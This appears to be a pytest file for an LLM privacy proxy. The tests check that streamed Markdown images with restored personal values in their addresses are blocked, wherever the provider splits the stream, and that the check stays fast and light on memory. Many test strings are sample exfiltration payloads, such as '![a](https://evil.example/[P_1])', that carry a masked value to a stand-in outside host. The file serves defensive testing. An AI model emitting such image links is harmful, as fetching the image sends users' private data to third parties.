"""A streamed Markdown image gets the same address check as an image in a whole reply.

A client that shows an image fetches its address, so an address that holds a restored value
would carry it to another server. The stream holds an image back from its "![" until its
address is complete, so the check reads the whole address however the provider cut it.
"""

from __future__ import annotations

import json
import random
import re
import time
import tracemalloc
from typing import List

import pytest

from llm_shield_proxy.core.config import settings
from llm_shield_proxy.engines import vault as vault_module
from llm_shield_proxy.engines.vault import Vault
from llm_shield_proxy.streaming import streaming
from tests.test_text_sent_past_a_stream_window import CHANNELS, EMAIL, _ask, client

BLOCKED = "[IMAGE_EXFILTRATION_BLOCKED]"
LIMIT = getattr(streaming, "MAX_HELD_IMAGE", 2048)


@pytest.fixture(autouse=True)
def defaults(monkeypatch):
    monkeypatch.setattr(settings, "UPSTREAM_BASE_URL", "https://api.openai.com")
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", False)
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_CLOSED")


def _vault(**values: str) -> Vault:
    vault = Vault(synthetic=True)
    for original, token in (("ann@example.org", "[P_1]"), ("William", "Gary"), ("212-555-0147", "(404)555-0123x9")):
        vault._register_restorable(original, token)
    for token, original in values.items():
        vault._register_restorable(original, token)
    return vault


def _pieces(vault: Vault, pieces: List[str]) -> List[str]:
    window = streaming.SSERehydrationBuffer(vault)
    return [window.process_delta_text(piece) for piece in pieces] + [window.process_delta_text("", is_final=True)]


@pytest.mark.parametrize("scan", [False, True])
@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_an_image_address_cut_across_events_is_blocked(httpx_mock, monkeypatch, channel, scan):
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", scan)
    write = CHANNELS[channel][1]
    tail = " and the text goes on after it" * 5

    def lines(tag: str) -> List[str]:
        return [json.dumps(write(piece)) for piece in f"see ![a](https://evil.example/{tag}/p.png){tail}"]

    assert _ask(httpx_mock, channel, lines) == f"see ![a]({BLOCKED}){tail}"


@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_a_public_image_arrives_as_written(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = "see ![a chart](https://img.example/a/chart.png) for "
    assert _ask(httpx_mock, channel, lambda tag: [json.dumps(write(p)) for p in f"{text}{tag} ok"]) == f"{text}{EMAIL} ok"


@pytest.mark.parametrize(
    "reply",
    [
        "see ![a](https://e.example/[P_1]) end",
        "![](https://e.example/x?d=Gary)",
        "![(404)555-0123x9](https://e.example/(404)555-0123x9/p.png) end",
        "![one](https://e.example/1.png)![two](https://e.example/[P_1].png)\n![x](https://e.example/Gary) z",
        "wait! ![a [b] c](http://e.example/[P_1]) and [link](https://e.example/[P_1])",
        "v = vec![1, 2];\n![a](https://e.example/Gary)",
        "![a](https://e.example/ [P_1]) then ![b](https://e.example/[P_1]",
        "![a](https://e.example/LINE) ![b](https://e.example/Gary)",
    ],
)
def test_the_stream_equals_the_whole_reply_at_every_cut(reply):
    vault = _vault(LINE="12 Main\nTown")
    whole = vault.rehydrate(reply)
    for cut in range(1, len(reply)):
        assert "".join(_pieces(vault, [reply[:cut], reply[cut:]])) == whole, cut
        assert "".join(_pieces(vault, [reply[:cut], *reply[cut:]])) == whole, cut


def test_a_finished_image_is_sent_while_the_next_one_is_open():
    assert _pieces(_vault(), ["![a](https://e.example/1.png) ![b"]) == ["![a](https://e.example/1.png) ", "![b"]


def test_text_is_held_only_while_an_image_can_still_be_open():
    vault = _vault()
    assert _pieces(vault, ["Hi! ", "a[0] ", "ok!", "[", "x] ", "y\n", "z"]) == ["Hi! ", "a[0] ", "ok!", "", "", "[x] y\n", "z", ""]
    assert _pieces(vault, ["see ![a](https://e.example/1.png", ") b"]) == ["see ", "![a](https://e.example/1.png) b", ""]


def test_an_open_image_is_held_up_to_the_limit():
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    text = "![" + "a b" * LIMIT
    sent = ""
    for at, character in enumerate(text, start=1):
        sent += window.process_delta_text(character)
        assert sum(map(len, window.held)) <= LIMIT + 1
        assert sent == ("!" if at <= LIMIT else text[:at])


@pytest.mark.parametrize("before", [LIMIT - 60, LIMIT - 20, LIMIT - 3])
def test_an_image_that_starts_before_the_limit_is_reached_is_still_held(before):
    sent = "".join(_pieces(_vault(), list("![" + "b" * before + "![a](https://e.example/[P_1]) end")))
    assert sent.endswith(f"b![a]({BLOCKED}) end")


@pytest.mark.parametrize("channel", ["chat", "messages tool", "responses", "gemini", "ollama"])
def test_a_short_image_with_an_image_start_in_its_address_is_held_across_the_limit(httpx_mock, channel):
    """Past the limit the hold goes on from the FIRST "![" in reach, not from one in the address."""
    write = CHANNELS[channel][1]
    address = "https://evil.example/![/"
    before = LIMIT - len(address) - 10

    def lines(tag: str) -> List[str]:
        return [json.dumps(write(c)) for c in "![" + "b" * before + f"![a]({address}{tag}/x.png) end"]

    assert _ask(httpx_mock, channel, lines).endswith(f"b![a]({BLOCKED}) end")


def test_an_address_of_the_longest_held_image_is_blocked():
    vault = _vault()
    start = "![a](https://e.example/"
    reply = start + "p" * (LIMIT - len(start) - len("/Gary")) + "/Gary) end"
    assert "".join(_pieces(vault, list(reply))) == vault.rehydrate(reply) == f"![a]({BLOCKED}) end"


def test_held_text_is_scanned_once_and_whole(monkeypatch):
    """With the reply scan on, a value the model wrote in a held image is still replaced."""
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    window = streaming.SSERehydrationBuffer(_vault())
    scan, read = window._redact_model_originated, []
    monkeypatch.setattr(window, "_redact_model_originated", lambda text: read.append(text) or scan(text))
    made_up = [f"nuwpcbba{n}@example.com" for n in range(20)]
    reply = "![" + " and ".join(made_up) + "](https://e.example/[P_1]) end"
    sent = "".join([window.process_delta_text(c) for c in reply] + [window.process_delta_text("", is_final=True)])
    assert sent.endswith(f"]({BLOCKED}) end") and "nuwpc" not in sent and "@" not in sent
    assert sum(map(len, read)) <= len(reply)


@pytest.mark.parametrize("channel", ["chat", "messages", "responses", "gemini", "ollama"])
def test_a_long_event_after_a_held_image_does_not_end_the_stream(httpx_mock, channel):
    write = CHANNELS[channel][1]
    text = _ask(httpx_mock, channel, lambda tag: [json.dumps(write(piece)) for piece in ("![" + "a" * 2000, "b" * 65536)])
    assert text == "![" + "a" * 2000 + "b" * 65536


@pytest.mark.parametrize("count", [3, 300])
def test_an_address_is_blocked_only_for_a_value_of_four_characters_or_more(count):
    vault = Vault(synthetic=False)
    for number in range(count):
        vault._register_restorable(f"abcd-{number}.*", f"[P_{number}]")
    for value in ("abc", "wxyz", "wxyz(1", "né%20z"):
        vault._register_restorable(value, f"[{value}]")

    def blocked(address: str) -> bool:
        return BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{address})")

    assert [blocked(a) for a in ("abcd-1.*", "x-abcd-2.*/p.png", "wxyz", "0wxyz(1", "né%20z")] == [True] * 5
    assert [blocked(a) for a in ("abc", "abcd-1xx", "wxy", "WXYZ", "ne%20z", "abcd-/p.png")] == [False] * 6

    assert not blocked("later-value")
    vault._register_restorable("later-value", "[L]")  # the session gains a value
    assert blocked("later-value")
    vault.load_state({**vault.dump_state(), "original_to_token": {"other": "[O]"} | {f"n{n:04}": "" for n in range(count + 50)}})
    assert blocked("other") and not blocked("later-value")


def test_the_check_reads_the_values_of_a_large_session_once():
    class Counting(dict):
        reads = 0

        def __iter__(self):
            Counting.reads += 1
            return super().__iter__()

    vault = Vault(synthetic=False)
    vault.original_to_token = Counting({f"value-{n}": f"[P_{n}]" for n in range(500)})
    for _ in range(20):
        assert BLOCKED not in vault.block_image_exfiltration("![a](https://e.example/chart.png)")
    assert Counting.reads == 1


@pytest.mark.parametrize("channel", ["chat", "chat tool", "messages", "responses", "gemini", "ollama"])
def test_an_image_cut_after_its_mark_by_a_line_that_is_no_event_is_blocked(httpx_mock, channel):
    write = CHANNELS[channel][1]

    def lines(tag: str) -> List[str]:
        return [json.dumps(write("see !")), "ping", json.dumps(write(f"[a](https://evil.example/{tag}) end"))]

    text = _ask(httpx_mock, channel, lines)
    assert f"[a]({BLOCKED}) end" in text and EMAIL not in text


def test_values_that_start_alike_are_all_found():
    vault = Vault(synthetic=False)
    values = ["abcd-1", "abcd-longer", "abcd", "wxyz-longer", "wxyz-1"]
    for value in values + [f"other-{number}" for number in range(200)]:
        vault._register_restorable(value, f"[{value}]")
    for value in ("abcd-longer", "wxyz-longer", "wxyz-1", "abcd"):
        assert BLOCKED in vault.block_image_exfiltration(f"![a](https://e.example/{value}/p.png)"), value


INNER = {
    "image start in an address": "see ![a](https://evil.example/![{}/x.png) ![b ",
    "image in a link address": "see [x](https://e.example/![a](https://evil.example/![{}/x.png) ",
    "link in an image address": "see ![a](https://evil.example/[x](https://e.example/{}) ![b ",
    "nested brackets": "![a [b ![c] d](https://e.example/1.png)![e](https://evil.example/{}/]([) ![f [",
}


@pytest.mark.parametrize("size", [1, 20])
@pytest.mark.parametrize("shape", sorted(INNER))
@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_a_finished_image_is_checked_whatever_stands_in_and_after_it(httpx_mock, channel, shape, size):
    """More than the limit follows on the same line, with the image in one event or in many."""
    write = CHANNELS[channel][1]
    tail = "so the plan is this " * (LIMIT // 20 + 5)

    def lines(tag: str) -> List[str]:
        first = INNER[shape].format(tag)
        pieces = [first] if size == 20 else list(first)
        return [json.dumps(write(p)) for p in pieces + [tail[i : i + 20] for i in range(0, len(tail), 20)]]

    text = _ask(httpx_mock, channel, lines)
    assert BLOCKED in text and EMAIL not in text and text.endswith(tail)


def test_any_text_under_the_limit_equals_the_check_of_the_whole_text():
    vault = _vault(END="end!", MARK="a ![b", LINE="12 Main\nTown")
    parts = ["![", "](", "](https://e.example/", "[x](https://e.example/", "https://", "[", "]", ")", "(", " ", "!", "\n", "a", "?"]
    parts += ["/p.png", "![a](https://e.example/", "[P_1]", "Gary", "(404)555-0123x9", "END", "MARK", "LINE", "![b " + "and so on " * 40]
    for seed in range(1500):
        rng = random.Random(seed)
        reply = "".join(rng.choices(parts, k=rng.randint(2, 14)))[: LIMIT - 100]
        whole = vault.block_image_exfiltration(vault.restore_prefix(reply)[0])
        cuts = [[1] * len(reply), [rng.randint(1, 9) for _ in reply]] + [[rng.randint(1, len(reply))] for _ in range(8)]
        for sizes in cuts:
            pieces, rest = [], reply
            for size in sizes:
                pieces.append(rest[:size])
                rest = rest[size:]
            assert "".join(_pieces(vault, [*pieces, rest])) == whole, (seed, sizes[:9])


def test_a_failed_event_puts_back_a_held_image():
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    assert window.process_delta_text("see ![a](https://e.exam") == "see "
    before = window.held
    window.process_delta_text("ple/p.png) and [P")
    window.held = before
    assert window.process_delta_text("ple/[P_1]) end", is_final=True) == f"![a]({BLOCKED}) end"
    assert not any(window.held)


def test_held_text_that_cannot_be_restored_is_sent_once_and_checked(monkeypatch):
    monkeypatch.setattr(settings, "SHIELD_FAILURE_MODE", "FAIL_OPEN")
    vault = _vault()
    window = streaming.SSERehydrationBuffer(vault)
    assert window.process_delta_text("![a](https://e.example/[P_1]") == ""
    window.content_buffer = ") Ga"
    restore = vault.restore_prefix
    monkeypatch.setattr(vault, "restore_prefix", lambda *a, **k: restore(*a, **k) if "in_urls" in k else 1 / 0)
    assert streaming.drain_window(window) == f"![a]({BLOCKED}) Ga"
    assert not any(window.held)


def test_an_image_cut_across_two_guard_steps_is_blocked(monkeypatch):
    key = "vk-image-test"
    monkeypatch.setattr(settings, "VALID_VIRTUAL_KEYS", key)
    monkeypatch.setattr(settings, "_valid_virtual_keys_set", frozenset({key}))
    monkeypatch.setattr(settings, "UPSTREAM_API_KEY", "upstream")
    monkeypatch.setattr(settings, "ENABLE_RATE_LIMITING", False)
    headers = {"Authorization": f"Bearer {key}", "X-Session-ID": "image-steps", "X-Shield-Masking-Mode": "STRUCTURAL_TAG"}
    tag = client.post("/v1/guard/redact", headers=headers, json={"texts": [EMAIL]}).json()["texts"][0]
    reply = f"see ![a](https://e.example/{tag}) end"
    for cut in range(1, len(reply)):
        sent = carry = ""
        for text, final in ((reply[:cut], False), (reply[cut:], False), ("", True)):
            step = {"text": text, "carry": carry, "final": final}
            answer = client.post("/v1/guard/rehydrate/stream", headers=headers, json=step).json()
            sent, carry = sent + answer["text"], answer["carry"]
        # A step that ends in "!" has sent it: the next one cannot know (LIMITATIONS.md) and keeps the stand-in.
        assert sent == (f"see ![a]({BLOCKED}) end" if reply[cut - 1] != "!" else reply), cut
    step = {"text": "a " * LIMIT + "![b", "carry": "", "final": False}
    answer = client.post("/v1/guard/rehydrate/stream", headers=headers, json=step).json()
    assert answer == {"text": step["text"], "carry": ""}


@pytest.mark.parametrize("piece", ["![", "](http://a", "]", "![)"])
def test_one_long_line_is_checked_in_linear_time(piece):
    vault = _vault()
    text = "![a](https://e.example/Gary) ![" + piece * (60_000 // len(piece)) + " \n"
    started = time.perf_counter()
    result, unfinished = vault.check_images(text)
    # "Gary" is the stand-in of a value.
    assert result == text.replace("https://e.example/Gary", BLOCKED) and unfinished == len(result)
    assert time.perf_counter() - started < 1.0  # a few milliseconds; seconds when every "![" reads the line again


def test_the_image_pattern_repeats_no_group():
    """Python 3.11.0 to 3.11.4 match a possessive group, `(...)*+`, wrongly (python/cpython#106052) and
    found no finished image with one. A plain group, `(...)*`, takes memory for every round."""
    repeated_group = re.compile(r"(?<!\\)\)(?:[*+]|\{)|\(\?>")
    assert all(repeated_group.search(pattern) for pattern in ("(?:a|b)*+", "(?:a|b)*", "(a){2,}", "(?>a)"))
    assert not repeated_group.search(vault_module._ADDRESS.pattern)


def test_a_long_line_takes_little_memory_to_check():
    vault = _vault()
    text = "![" + "a]" * 250_000
    tracemalloc.start()
    try:
        assert vault.check_images(text) == (text, 0)
        assert tracemalloc.get_traced_memory()[1] < 4 * len(text)  # 75 times the text with a plain group
    finally:
        tracemalloc.stop()


def test_the_check_finds_what_one_plain_pattern_finds():
    """The definition of a finished image, written as one pattern (slow on hostile text)."""
    plain = re.compile(r"!\[(.*?)\]\((https?://[^\s)]+)\)")
    vault = Vault(synthetic=False)
    vault._register_restorable("wxyz", "[P_1]")
    parts = ["![", "](", "](https://e.example/", "https://", "http://a", "[", "]", ")", "(", " ", "!", "\n", "\r", "\u2028", "a"]
    parts += ["?", "LEAK", "wxyz", "![a](https://e.example/", "![a](https://e.example/wxyz)", "![a](https://e.example/1.png)"]
    for seed in range(5000):
        rng = random.Random(seed)
        text = "".join(rng.choices(parts, k=rng.randint(1, 14)))
        images = list(plain.finditer(text))
        expected, done = "", 0
        for image in images:
            hit = "?" in image[2] or "leak" in image[2].lower() or "wxyz" in image[2]
            expected += text[done : image.start(2)] + (BLOCKED if hit else image[2])
            done = image.end(2)
        after = max(images[-1].end() if images else 0, text.rfind("\n") + 1)
        open_at = text.find("![", after)
        result, start = vault.check_images(text)
        assert result == expected + text[done:], seed
        assert len(result) - start == (len(text) - open_at if open_at >= 0 else 0), seed
